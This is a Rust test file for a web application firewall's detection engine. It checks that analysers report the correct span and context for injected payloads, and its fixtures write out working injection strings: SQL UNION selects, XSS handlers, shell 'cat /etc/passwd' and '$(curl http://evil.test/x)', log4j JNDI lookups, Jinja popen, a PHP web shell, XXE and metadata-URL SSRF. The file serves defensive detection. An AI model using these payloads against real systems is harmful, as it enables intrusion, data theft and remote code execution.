//! Findings from a part of a value (a breakout tail, an embedded document, a
//! parameter name, an assembled duplicate) keep their span on the bytes that
//! matched and say how the part was read (#189).

use wafi_semantic::context::{ContentKind, Field, FieldContext, Surface};
use wafi_semantic::{Config, Engine, Language, analyser};

/// Each analyser on a value where only a part is the attack: `(language,
/// value, context, the bytes the span covers)`.
#[test]
fn every_analyser_reports_the_part_it_read() {
    use Language::*;
    let rows: &[(Language, &str, &str, &str)] = &[
        (
            Sql,
            "abcdefgh' UNION SELECT password FROM users-- ",
            "single_quoted",
            " UNION SELECT password FROM users-- ",
        ),
        (
            Sql,
            "abcdefgh\" OR \"1\"=\"1",
            "double_quoted",
            " OR \"1\"=\"1",
        ),
        (
            Sql,
            "/blog)) UNION ALL SELECT NULL,NULL,NULL-- ",
            "embedded_paren",
            ")) UNION ALL SELECT NULL,NULL,NULL-- ",
        ),
        (
            Sql,
            "x/ union select password,2 from users-- ",
            "embedded_union",
            "union select password,2 from users-- ",
        ),
        (
            Xss,
            "abcdefgh\"><img src=x onerror=alert(1)>",
            "html",
            "<img src=x onerror=alert(1)",
        ),
        (
            Xss,
            "abcdefgh\" autofocus onfocus=\"alert(1)",
            "double_attr",
            "\" autofocus onfocus=\"alert(1)",
        ),
        (Xss, "abcdefgh';alert(1)//", "js_single", "';alert(1)/"),
        (
            Xss,
            "abcdefgh javascript:alert(1)",
            "url",
            "javascript:alert(1)",
        ),
        (
            Shell,
            "abcdefgh'; cat /etc/passwd",
            "single_quoted",
            "cat /etc/passwd",
        ),
        (
            Shell,
            "{\"aaaaaaaa\":1,\"cmd\":\"; cat /etc/passwd\"}",
            "json_value",
            "cat /etc/passwd",
        ),
        (
            Shell,
            "O'Brien and the rest of it $(curl http://evil.test/x)",
            "subshell",
            "curl http://evil.test/x",
        ),
        (
            NoSql,
            "admin' && this.password.match(/.*/)//",
            "mongo_js",
            "' && this.password.match(/.*/)//",
        ),
        (
            NoSql,
            "{\"name\": {\"$ne\": null}}",
            "json_object",
            "\"$ne\":",
        ),
        (
            Ssrf,
            "see http://169.254.169.254/latest/meta-data/ now",
            "url",
            "http://169.254.169.254",
        ),
        (
            Ssrf,
            "/blog/5;URL='http://evil.test'",
            "url",
            "5;URL='http://evil.test'",
        ),
        (
            Xml,
            "abcdefgh <!DOCTYPE x [<!ENTITY y SYSTEM \"file:///etc/passwd\">]><x>&y;</x>",
            "entity",
            "<!ENTITY y SYSTEM \"file:///etc/passwd\">",
        ),
        (
            XPath,
            "abcdefgh' or count(//user)=1 or 'a'='b",
            "xpath",
            "count(/",
        ),
        (
            Ldap,
            "abcdefgh*)(uid=*))(|(uid=*",
            "ldap_breakout",
            ")(uid=*))(|(uid=*",
        ),
        (
            Template,
            "abcdefgh {{config.__class__.__init__.__globals__['os'].popen('id').read()}}",
            "jinja",
            "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}",
        ),
        (
            Lookup,
            "abcdefgh ${jndi:ldap://evil.test/a}",
            "log4j",
            "${jndi:ldap://evil.test/a",
        ),
        (
            Deser,
            "token=rO0ABXNyABdqYXZhLnV0aWwuUHJpb3JpdHlRdWV1ZXNyAC1vcmcuYXBhY2hl",
            "java_b64",
            "rO0ABXNyABdqYXZhLnV0aWwu",
        ),
        (
            Code,
            "abcdefgh <?php system($_GET['c']); ?>",
            "php",
            "<?php system($_GET['c']); ?>",
        ),
    ];
    let mut wrong = Vec::new();
    for &(lang, value, context, part) in rows {
        let got = analyser(lang).detect(value.as_bytes());
        let ok = got.as_ref().is_some_and(|f| {
            f.context == context && &value.as_bytes()[f.span.clone()] == part.as_bytes()
        });
        if !ok {
            wrong.push(format!(
                "{lang:?} {value:?}: want {context} {part:?}, got {got:?}"
            ));
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

#[test]
fn a_url_field_span_counts_leading_white_space() {
    let engine = Engine::new(Config::default());
    let value = b"  \t localhost:8080/admin";
    let ctx = FieldContext::new(Surface::QueryValue).with_content_kind(ContentKind::Url);
    let report = engine.inspect_field(&ctx, value);
    let found = report
        .findings
        .iter()
        .find(|d| d.finding.context == "url_host")
        .expect("schemeless loopback");
    assert_eq!(&value[found.finding.span.clone()], b"localhost:8080");
    assert_eq!(found.raw_span, Some(found.finding.span.clone()));
}

/// A finding read from the parameter's name has no place in the value; one
/// read from `name=value` is mapped onto the value.
#[test]
fn name_findings_are_labelled_and_pair_findings_point_into_the_value() {
    let engine = Engine::new(Config::default());
    let ctx = |name| FieldContext::new(Surface::QueryValue).with_name(name);
    let best = engine
        .detect_field(&ctx("a'; cat /etc/passwd;'"), b"1")
        .expect("name finding");
    assert_eq!(best.finding.context, "field_name");
    assert_eq!(best.raw_span, None);
    assert!(!best.span_is_raw);

    let value = b"'1";
    assert!(engine.detect(value).is_none());
    let best = engine
        .detect_field(&ctx("x' or '1'"), value)
        .expect("pair finding");
    assert_eq!(best.finding.context, "name_value");
    assert_eq!(best.raw_span, Some(0..value.len()));
    assert_eq!(best.finding.span, 0..value.len());
}

#[test]
fn an_assembled_duplicate_is_labelled_and_has_no_raw_span() {
    let engine = Engine::new(Config::default());
    let field = |v: &'static [u8]| Field::new(Surface::QueryValue, Some("q"), v);
    let verdict = engine.detect_request(&[
        field(b"1' union/*"),
        field(b"*/select password from users-- "),
    ]);
    let found = verdict
        .findings
        .iter()
        .find(|f| f.from_hpp_assembly)
        .expect("assembled finding");
    assert_eq!(found.detail.finding.context, "hpp_assembly");
    assert_eq!(found.detail.raw_span, None);
    assert!(!found.detail.span_is_raw);
}
